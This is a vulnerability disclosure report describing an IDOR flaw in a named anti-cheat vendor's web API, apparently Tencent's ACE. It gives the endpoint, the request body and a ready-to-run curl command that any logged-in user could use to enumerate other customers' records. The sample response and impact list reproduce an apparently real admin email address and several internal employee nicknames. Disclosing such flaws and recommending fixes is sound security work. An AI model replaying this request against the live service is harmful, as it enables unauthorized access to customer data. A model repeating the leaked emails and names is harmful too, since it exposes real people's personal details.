# ACE-2024-02: IDOR — Admin Data & Client Information Disclosure

**Severity:** CRITICAL
**Status:** Confirmed (450+ games enumerated)
**Date:** 2026-09-01

## Endpoint

```
POST https://intl.anticheatexpert.com/cgi/game_info
Content-Type: application/json
Cookie: <any authenticated session>
```

## Request

```json
{"game_id": "24011", "page_type": "21"}
```

## Response (truncated)

```json
{
  "ret": 0,
  "info": {
    "admin": "386092898@qq.com",
    "buyer": "v_xheliang",
    "service_list": [
      {
        "service_name": "ios_anti_cheat_pro",
        "purchase_date": "2024-03-15",
        "deadline": "2050-12-31",
        "status": 1
      }
    ]
  }
}
```

## Prerequisites

Same as ACE-2024-01: any authenticated session, no game binding required.

## Reproduction

```bash
curl -sk -X POST https://intl.anticheatexpert.com/cgi/game_info \
  -H "Content-Type: application/json" \
  -H "Cookie: ibox_auth_user_token=<TOKEN>; af8e8a5b95037d16=<SESSION>" \
  -d '{"game_id":"24011","page_type":"21"}'
```

## Impact

- **450+ games** fully enumerated
- **254 unique admin email addresses** exposed (personal and corporate)
- **28 @tencent.com internal addresses** (Tencent employee emails)
- **16 internal dev-nicknames** (buyers): `v_hhgfhuang`, `v_lmjielong`, `v_xheliang`, `v_xinxindai`, etc.
- Full **service list** per game: service names, purchase dates, deadlines, statuses
- Contract details (service deadlines extending to 2050)
- Internal organizational structure of Tencent's ACE team visible through buyer names

## Data Exposure Summary

| Category | Count |
|----------|-------|
| Games enumerated | 450+ |
| Unique admin emails | 254 |
| @tencent.com emails | 28 |
| Internal buyer nicks | 16 |
| Service records | ~1,800 |

## Remediation

- Enforce game-level authorization for `page_type=21`
- Admin emails and buyer names should never be visible to non-owners
- Audit all `page_type` values (1-30+) for similar IDOR patterns
